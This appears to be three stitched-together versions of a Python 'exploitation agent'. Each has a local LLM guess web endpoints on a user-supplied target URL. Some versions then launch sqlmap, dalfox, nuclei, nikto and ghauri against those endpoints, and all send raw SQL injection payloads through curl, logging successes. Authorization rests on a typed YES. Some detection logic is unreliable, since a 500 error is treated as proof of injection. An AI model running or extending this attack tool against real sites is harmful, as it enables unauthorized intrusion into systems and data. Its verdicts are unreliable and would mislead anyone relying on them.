import subprocess
import sys
import json
import os
import re
import shlex
from openai import OpenAI
from datetime import datetime

client = OpenAI(base_url="http://localhost:11434/v1", api_key="ollama")
os.makedirs("evidence_logs", exist_ok=True)

# --- 1. TOOL INSTALLATION ---
def ensure_tools():
    tools = ["sqlmap", "dalfox", "nuclei", "nikto"]
    missing = []
    for tool in tools:
        if subprocess.run(["which", tool], capture_output=True).returncode != 0:
            missing.append(tool)
    if missing:
        print(f"[*] Installing missing tools: {', '.join(missing)}")
        # Attempt apt install (works for sqlmap, nikto, dalfox on Kali)
        subprocess.run(["sudo", "apt", "install", "-y"] + missing, check=False)
        # Nuclei often needs go install or a direct binary; if apt fails, we note it.
        for tool in missing:            if subprocess.run(["which", tool], capture_output=True).returncode != 0:
                print(f"[!] {tool} still missing. Please install manually.")

# --- 2. SAFETY & AUTHORIZATION ---
print("=" * 70)
print("ULTIMATE MULTI-TOOL EXPLOITATION AGENT")
print("=" * 70)
target_url = input("Enter the target URL (e.g., http://localhost:8000): ").strip()

print("\n⚠️  LEGAL AUTHORIZATION REQUIRED")
auth = input("Do you have explicit written permission to test this target? (YES/NO): ").strip().upper()
if auth != "YES":
    print("\n❌ Authorization denied. Exiting.")
    sys.exit(1)

ensure_tools()

# --- 3. AI GENERATES ENDPOINTS ---
print(f"\n[*] Asking Qwen to guess vulnerable endpoints on {target_url}...\n")
prompt = f"""
You are an expert penetration tester. Target URL: {target_url}
Guess 3 common endpoints that might have SQL Injection or XSS.
Output ONLY the endpoint paths, one per line. Example:
/search?q=test
/login
/post/1
"""
res = client.chat.completions.create(
    model="qwen2.5:0.5b",
    messages=[{"role": "user", "content": prompt}],
    timeout=180
)

try:
    endpoints = [line.strip() for line in res.choices[0].message.content.split('\n') if line.strip().startswith('/')]
    if not endpoints:
        print("[!] AI failed to generate endpoints. Raw output:")
        print(res.choices[0].message.content)
        sys.exit(1)
except Exception as e:
    print(f"[!] AI error: {e}")
    sys.exit(1)

print(f"[*] AI guessed {len(endpoints)} endpoints.\n")
print("=" * 70)

results_log = []
timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

# --- 4. RUN TOOLS ON EACH ENDPOINT ---
for i, endpoint in enumerate(endpoints, 1):
    print(f"\n>>> ENDPOINT #{i}: {endpoint}")
    
    # Ensure endpoint has a parameter for testing
    if "?" not in endpoint:
        test_url = f"{target_url}{endpoint}?id=1"
    else:
        test_url = f"{target_url}{endpoint}"

    print(f"    Testing URL: {test_url}\n")

    # --- TOOL A: SQLMap (SQL Injection) ---
    print("    [SQLMap] Running SQL Injection scan...")
    cmd = ["sqlmap", "-u", test_url, "--batch", "--level=1", "--risk=1", "--threads=2", "--timeout=10", "--flush-session"]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        output = result.stdout + result.stderr
        
        # Extract payload if vulnerable
        payload_used = "N/A"
        if "is vulnerable" in output.lower() or ("parameter" in output.lower() and "injectable" in output.lower()):
            # Try to grab the payload line
            match = re.search(r'Payload: (.*)', output, re.IGNORECASE)
            if match: payload_used = match.group(1).strip()
            verdict = "✅ SUCCESS - SQL Injection Found"
        elif "not injectable" in output.lower():
            verdict = "❌ FAILED - Not injectable"
        elif "404" in output or "Not Found" in output:
            verdict = "❌ FAILED - Endpoint 404"
        else:
            verdict = "❌ FAILED - Inconclusive"
            
        print(f"      -> {verdict}")
        print(f"      -> Payload: {payload_used}\n")
        results_log.append({"tool": "sqlmap", "endpoint": endpoint, "verdict": verdict, "payload": payload_used})
    except Exception as e:
        print(f"      -> ⚠️ ERROR: {e}\n")

    # --- TOOL B: Dalfox (XSS) ---
    print("    [Dalfox] Running XSS scan...")
    # Dalfox uses standard url argument
    cmd = ["dalfox", "url", test_url, "--silence"]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        output = result.stdout + result.stderr
        
        # Dalfox prints [V] or [POC][V] for verified XSS
        if "[V]" in output or "[POC][V]" in output or "XSS found" in output.lower():
            verdict = "✅ SUCCESS - XSS Found"
            # Extract the payload line if possible
            match = re.search(r'\[V\] (.*)', output)
            payload = match.group(1) if match else "See dalfox output"
        elif "404" in output or "Not Found" in output:
            verdict = "❌ FAILED - Endpoint 404"
            payload = "N/A"
        else:
            verdict = "❌ FAILED - No XSS"
            payload = "N/A"
            
        print(f"      -> {verdict}")
        print(f"      -> Payload: {payload}\n")
        results_log.append({"tool": "dalfox", "endpoint": endpoint, "verdict": verdict, "payload": payload})
    except Exception as e:
        print(f"      -> ⚠️ ERROR: {e}\n")

    # --- TOOL C: Nuclei (General Web Vulnerabilities) ---
    print("    [Nuclei] Running template-based scan...")
    # We use -jsonl for parseable output
    cmd = ["nuclei", "-u", test_url, "-jsonl", "-silent"]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        output = result.stdout
        
        # Nuclei prints JSON per finding
        if output.strip():
            verdict = "✅ SUCCESS - Nuclei Found Issues"
            try:
                # Grab first finding ID
                first_finding = json.loads(output.splitlines()[0])
                payload = first_finding.get("info", {}).get("name", "See JSON")
            except:
                payload = "See raw output"
        else:
            verdict = "❌ FAILED - No Templates Matched"
            payload = "N/A"
            
        print(f"      -> {verdict}")
        print(f"      -> Finding: {payload}\n")
        results_log.append({"tool": "nuclei", "endpoint": endpoint, "verdict": verdict, "payload": payload})
    except Exception as e:
        print(f"      -> ⚠️ ERROR: {e}\n")

    # --- TOOL D: Nikto (Web Server Vulnerabilities) ---
    print("    [Nikto] Running web server scan...")
    # Nikto doesn't do parameters well, but we can scan the host
    # We extract the host part for Nikto
    host = test_url.split('?')[0]
    cmd = ["nikto", "-h", host, "-nointeractive"]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        output = result.stdout + result.stderr
        
        # Nikto prints + for findings
        if "+ " in output and ("OSVDB" in output or "CVE" in output or "found" in output.lower()):
            verdict = "✅ SUCCESS - Server Issues Found"
            # Grab first finding line
            match = re.search(r'\+ (.*)', output)
            payload = match.group(1) if match else "See nikto output"
        else:
            verdict = "❌ FAILED - No Server Issues"
            payload = "N/A"
            
        print(f"      -> {verdict}")
        print(f"      -> Finding: {payload}\n")
        results_log.append({"tool": "nikto", "endpoint": endpoint, "verdict": verdict, "payload": payload})
    except Exception as e:
        print(f"      -> ⚠️ ERROR: {e}\n")

    print("-" * 70)

# --- 5. SAVE RESULTS ---
filename = f"evidence_logs/ultimate_scan_{timestamp}.json"
with open(filename, "w") as f:
    json.dump(results_log, f, indent=4)
print(f"\n[✅] Full results saved to {filename}")
import subprocess
import sys
import json
import os
import re
import time
from openai import OpenAI
from datetime import datetime

client = OpenAI(base_url="http://localhost:11434/v1", api_key="ollama")
os.makedirs("evidence_logs", exist_ok=True)

def clean_ansi(text):
    return re.sub(r'\x1b\[[0-9;]*m', '', text)

def ensure_tools():
    # Ensure sqlmap and ghauri are installed
    tools = ["sqlmap", "ghauri"]
    for tool in tools:
        if subprocess.run(["which", tool], capture_output=True).returncode != 0:
            print(f"[*] Installing {tool}...")
            if tool == "ghauri":
                subprocess.run(["pip3", "install", "ghauri"], check=False)
            else:
                subprocess.run(["sudo", "apt", "install", "-y", tool], check=False)

print("=" * 70)
print("DEDICATED SQL INJECTION AGENT (All Tools + Payloads)")
print("=" * 70)
target_url = input("Enter the target URL (e.g., http://localhost:8000): ").strip()

print("\n⚠️  LEGAL AUTHORIZATION REQUIRED")
auth = input("Do you have explicit written permission to test this target? (YES/NO): ").strip().upper()
if auth != "YES":
    print("\n❌ Authorization denied. Exiting.")
    sys.exit(1)

ensure_tools()

print(f"\n[*] Asking Qwen to guess vulnerable SQL endpoints on {target_url}...\n")
prompt = f"""
You are an expert penetration tester. Target URL: {target_url}
Guess 3 common endpoints that might have SQL Injection.
Output ONLY the endpoint paths, one per line.
Example:
/search?q=test
/login
/post/1
"""
res = client.chat.completions.create(
    model="qwen2.5:0.5b",
    messages=[{"role": "user", "content": prompt}],
    timeout=180
)

try:
    endpoints = [line.strip() for line in res.choices[0].message.content.split('\n') if line.strip().startswith('/')]
    print(f"[*] AI guessed {len(endpoints)} endpoints.\n")
except Exception as e:
    print(f"[!] AI error: {e}")
    sys.exit(1)

results_log = []
timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

# --- PAYLOAD LIST (SecLists) ---
# We load a small set of quick SQLi payloads from SecLists if available
payload_list = []
seclists_paths = [
    "/usr/share/seclists/Fuzzing/Databases/SQLi/quick-SQLi.txt",
    "/usr/share/seclists/Fuzzing/SQL Injection/Generic-SQLi.txt"
]
for path in seclists_paths:
    if os.path.exists(path):
        with open(path, 'r', errors='ignore') as f:
            payload_list = [line.strip() for line in f if line.strip()]
            break

if not payload_list:
    print("[!] SecLists payloads not found. Falling back to basic payloads.")
    payload_list = ["'", "\"", "1' OR '1'='1", "1' UNION SELECT NULL--"]

for i, endpoint in enumerate(endpoints, 1):
    print(f"\n>>> DOOR #{i}: {endpoint}")
    test_url = f"{target_url}{endpoint}?id=1" if "?" not in endpoint else f"{target_url}{endpoint}"
    print(f"    Testing URL: {test_url}\n")

    # --- TOOL 1: SQLMap ---
    print("    [SQLMap] Running SQL Injection scan...")
    cmd = ["sqlmap", "-u", test_url, "--batch", "--level=1", "--risk=1", "--threads=2", "--timeout=10", "--flush-session"]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        output = clean_ansi(result.stdout + result.stderr)
        
        if "is vulnerable" in output.lower():
            verdict = "✅ SUCCESS - SQLMap proved SQLi"
            match = re.search(r'Payload:\s*(.*?)(?=\n|\r)', output)
            payload = match.group(1).strip() if match else "See raw log"
            print(f"      -> {verdict}")
            print(f"      -> Payload: {payload}")
            results_log.append({"tool": "sqlmap", "endpoint": endpoint, "verdict": verdict, "payload": payload})
        elif "not injectable" in output.lower():
            verdict = "❌ FAILED - Not injectable"
            print(f"      -> {verdict}")
            results_log.append({"tool": "sqlmap", "endpoint": endpoint, "verdict": verdict, "payload": "N/A"})
        else:
            verdict = "❌ FAILED - Inconclusive"
            print(f"      -> {verdict}")
            results_log.append({"tool": "sqlmap", "endpoint": endpoint, "verdict": verdict, "payload": "N/A"})
    except subprocess.TimeoutExpired:
        print("      -> ⚠️ TIMEOUT")
    print("-" * 60)

    # --- TOOL 2: Ghauri ---
    print("    [Ghauri] Running SQL Injection scan...")
    cmd = ["ghauri", "-u", test_url, "--batch", "--level=1", "--risk=1", "--threads=2"]
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        output = clean_ansi(result.stdout + result.stderr)
        
        if "vulnerable" in output.lower() or "injectable" in output.lower():
            verdict = "✅ SUCCESS - Ghauri proved SQLi"
            match = re.search(r'Payload:\s*(.*?)(?=\n|\r)', output)
            payload = match.group(1).strip() if match else "See raw log"
            print(f"      -> {verdict}")
            print(f"      -> Payload: {payload}")
            results_log.append({"tool": "ghauri", "endpoint": endpoint, "verdict": verdict, "payload": payload})
        else:
            verdict = "❌ FAILED - Not injectable"
            print(f"      -> {verdict}")
            results_log.append({"tool": "ghauri", "endpoint": endpoint, "verdict": verdict, "payload": "N/A"})
    except subprocess.TimeoutExpired:
        print("      -> ⚠️ TIMEOUT")
    print("-" * 60)

    # --- TOOL 3: Raw Payloads (Manual) ---
    print(f"    [Raw Payloads] Testing {len(payload_list)} payloads...")
    for payload in payload_list[:10]:  # Limit to first 10 for speed
        encoded = payload.replace(" ", "%20").replace("'", "%27").replace("\"", "%22")
        test_payload_url = f"{test_url}?id={encoded}" if "?" not in test_url else f"{test_url}&id={encoded}"
        
        try:
            res = subprocess.run(["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}", test_payload_url], capture_output=True, text=True, timeout=5)
            status = res.stdout.strip()
            
            # A simple heuristic: if the server returns 500, it might be a SQL error
            if status == "500" or status == "200" and "sql" in res.stderr.lower():
                verdict = "✅ POTENTIAL SQLi (Error triggered)"
                print(f"      -> Tried Payload: {payload[:30]}... -> {verdict}")
                results_log.append({"tool": "raw_payload", "endpoint": endpoint, "verdict": verdict, "payload": payload})
            else:
                print(f"      -> Tried Payload: {payload[:30]}... -> ❌ FAILED")
        except Exception:
            pass
    print("-" * 60)

# Save Results
filename = f"evidence_logs/{timestamp}.json"
with open(filename, "w") as f:
    json.dump(results_log, f, indent=4)
print(f"\n[✅] Full SQLi evidence saved to {filename}")
import subprocess
import sys
import json
import os
import re
import time
from openai import OpenAI
from datetime import datetime

client = OpenAI(base_url="http://localhost:11434/v1", api_key="ollama")
os.makedirs("evidence_logs", exist_ok=True)

def clean_ansi(text):
    return re.sub(r'\x1b\[[0-9;]*m', '', text)

print("=" * 70)
print("DEDICATED SQL INJECTION AGENT (SQLMap + Raw Payloads)")
print("=" * 70)
target_url = input("Enter the target URL (e.g., http://localhost:8000): ").strip()

print("\n⚠️  LEGAL AUTHORIZATION REQUIRED")
auth = input("Do you have explicit written permission to test this target? (YES/NO): ").strip().upper()
if auth != "YES":
    print("\n❌ Authorization denied. Exiting.")
    sys.exit(1)

# Ensure SQLMap is installed
if subprocess.run(["which", "sqlmap"], capture_output=True).returncode != 0:
    print("[!] SQLMap missing. Installing...")
    subprocess.run(["sudo", "apt", "install", "-y", "sqlmap"], check=False)

print(f"\n[*] Asking Qwen to find the doors (endpoints) on {target_url}...\n")
prompt = f"""
You are an expert penetration tester. Target URL: {target_url}
Guess 3 common endpoints that might have SQL Injection.
Output ONLY the endpoint paths, one per line.
Example:
/search?q=test
/login
/post/1
"""
res = client.chat.completions.create(
    model="qwen2.5:0.5b",
    messages=[{"role": "user", "content": prompt}],
    timeout=180
)

try:
    endpoints = [line.strip() for line in res.choices[0].message.content.split('\n') if line.strip().startswith('/')]
    print(f"[*] AI found {len(endpoints)} doors to test.\n")
except Exception as e:
    print(f"[!] AI error: {e}")
    sys.exit(1)

results_log = []
timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")

# List of raw payloads to test manually if SQLMap fails
raw_payloads = [
    "1' OR '1'='1",
    "1' OR 1=1 --",
    "1' UNION SELECT NULL --",
    "admin' --",
    "' OR 1=1 --"
]

for i, endpoint in enumerate(endpoints, 1):
    print(f"\n>>> DOOR #{i}: {endpoint}")
    test_url = f"{target_url}{endpoint}?id=1" if "?" not in endpoint else f"{target_url}{endpoint}"
    print(f"    Testing URL: {test_url}\n")

    # --- TOOL 1: SQLMap ---
    print("    [SQLMap] Running automated scan...")
    cmd = ["sqlmap", "-u", test_url, "--batch", "--level=1", "--risk=1", "--timeout=15", "--flush-session"]
    
    try:
        result = subprocess.run(cmd, capture_output=True, text=True, timeout=120)
        output = clean_ansi(result.stdout + result.stderr)
        
        if "is vulnerable" in output.lower() or "injectable" in output.lower() and "not" not in output.lower():
            print("      -> ✅ SUCCESS we have a SQLi vulnerability here!")
            # Try to grab the payload
            match = re.search(r'Payload:\s*(.*?)(?=\n|\r)', output)
            payload = match.group(1).strip() if match else "SQLMap found it (See Log)"
            print(f"      -> Exact Payload: {payload}\n")
            results_log.append({"tool": "sqlmap", "endpoint": endpoint, "verdict": "SUCCESS", "payload": payload})
            continue # Move to next door, we already won here
            
        elif "not injectable" in output.lower():
            print("      -> ❌ FAILED, we don't have any SQLi vulnerability (SQLMap says safe)")
            results_log.append({"tool": "sqlmap", "endpoint": endpoint, "verdict": "FAILED", "payload": "N/A"})
            
        else:
            print("      -> ⚠️ SQLMap inconclusive. Trying raw payloads...")
            
    except subprocess.TimeoutExpired:
        print("      -> ⚠️ SQLMap timed out. Trying raw payloads...")

    # --- TOOL 2: Raw Payloads (If SQLMap fails) ---
    print("    [Raw Payloads] Manually testing known SQLi strings...")
    found_manual = False
    
    for payload in raw_payloads:
        # Encode the payload for the URL
        encoded = payload.replace(" ", "%20").replace("'", "%27").replace('"', "%22")
        
        # Construct the attack URL
        if "?" in test_url:
            attack_url = f"{test_url}&q={encoded}" # Change 'q' if needed
        else:
            attack_url = f"{test_url}?q={encoded}"
            
        print(f"      -> Trying Payload: {payload}")
        
        try:
            # We use curl to send the payload. We check the HTTP status code.
            res = subprocess.run(["curl", "-s", "-o", "/dev/null", "-w", "%{http_code}", attack_url], capture_output=True, text=True, timeout=5)
            status = res.stdout.strip()
            
            # If the server returns a 500 Internal Server Error, it likely crashed due to our SQL syntax
            if status == "500":
                print("         ✅ SUCCESS we have a SQLi vulnerability here! (Triggered Server Error)")
                print(f"         -> Payload that worked: {payload}\n")
                results_log.append({"tool": "raw_payload", "endpoint": endpoint, "verdict": "SUCCESS", "payload": payload})
                found_manual = True
                break # Stop testing other payloads for this door
            else:
                print(f"         ❌ FAILED (Status: {status})")
                
        except Exception:
            print("         ❌ FAILED (Timeout or Error)")

    if not found_manual:
        print("      -> ❌ FAILED, we don't have any SQLi vulnerability here.\n")
        results_log.append({"tool": "raw_payload", "endpoint": endpoint, "verdict": "FAILED", "payload": "N/A"})

    print("-" * 70)

# Save Results
filename = f"evidence_logs/{timestamp}.json"
with open(filename, "w") as f:
    json.dump(results_log, f, indent=4)
print(f"\n[✅] Evidence saved to {filename}")
